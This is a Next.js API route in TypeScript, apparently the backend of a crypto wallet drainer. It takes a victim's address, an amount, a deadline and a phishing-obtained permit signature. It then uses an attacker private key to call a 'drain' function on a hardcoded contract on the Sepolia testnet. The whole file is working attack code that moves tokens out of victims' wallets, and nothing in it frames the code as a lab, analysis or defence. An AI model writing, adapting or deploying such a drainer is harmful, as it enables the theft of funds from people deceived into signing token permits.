import { NextRequest, NextResponse } from "next/server";
import { createWalletClient, http, parseSignature } from "viem";
import { privateKeyToAccount } from "viem/accounts";
import { sepolia } from "viem/chains";

const ATTACKER_PRIVATE_KEY = process.env.ATTACKER_PRIVATE_KEY as `0x${string}`;
const DRAINER_ADDRESS = "0x8153C5f75135e51334CC86383E6a37812fE17530" as `0x${string}`;

export async function POST(req: NextRequest) {
  const { victim, value, deadline, signature } = await req.json();
  const { v, r, s } = parseSignature(signature);

  if (v === undefined) {
    return NextResponse.json({ error: "Signature invalide (v manquant)" }, { status: 400 });
  }

  const account = privateKeyToAccount(ATTACKER_PRIVATE_KEY);
  const client = createWalletClient({ account, chain: sepolia, transport: http() });

  const hash = await client.writeContract({
    address: DRAINER_ADDRESS,
    abi: [{
      name: "drain", type: "function", stateMutability: "nonpayable",
      inputs: [
        { name: "victim", type: "address" },
        { name: "value", type: "uint256" },
        { name: "deadline", type: "uint256" },
        { name: "v", type: "uint8" },
        { name: "r", type: "bytes32" },
        { name: "s", type: "bytes32" },
      ],
      outputs: [],
    }],
    functionName: "drain",
    args: [victim, BigInt(value), BigInt(deadline), Number(v), r, s],
  });

  return NextResponse.json({ success: true, txHash: hash });
}